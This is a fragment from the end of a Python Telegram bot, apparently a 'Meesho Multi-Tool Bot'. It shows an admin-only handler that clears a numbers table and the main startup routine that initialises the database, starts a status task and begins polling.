    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    with _db() as cx: cx.execute("DELETE FROM numbers"); cx.commit()
    await c.answer("DB cleared")
    await c.message.edit_text(f"{banner('ADMIN','👑')}🧹 DB cleared.", reply_markup=kb_admin())

# ============================================================
# MAIN
# ============================================================
async def main():
    db_init()
    print(f"🚀 Meesho Multi-Tool Bot starting...")
    print(f"👑 Admins: {admins_load()}")
    print(f"💾 Users: {len(USER_DB)} · JSONs: {db_count()} · FBs: {len(fb_list_load())}")
    global _status_task
    _status_task = asyncio.create_task(_status_refresher())
    await bot.delete_webhook(drop_pending_updates=True)
    print("✅ Bot running!")
    try: await dp.start_polling(bot)
    finally:
        if _status_task: _status_task.cancel()

if __name__ == "__main__":
    try: asyncio.run(main())
    except Exception as e:
        print(f"❌ ERROR: {e}"); traceback.print_exc()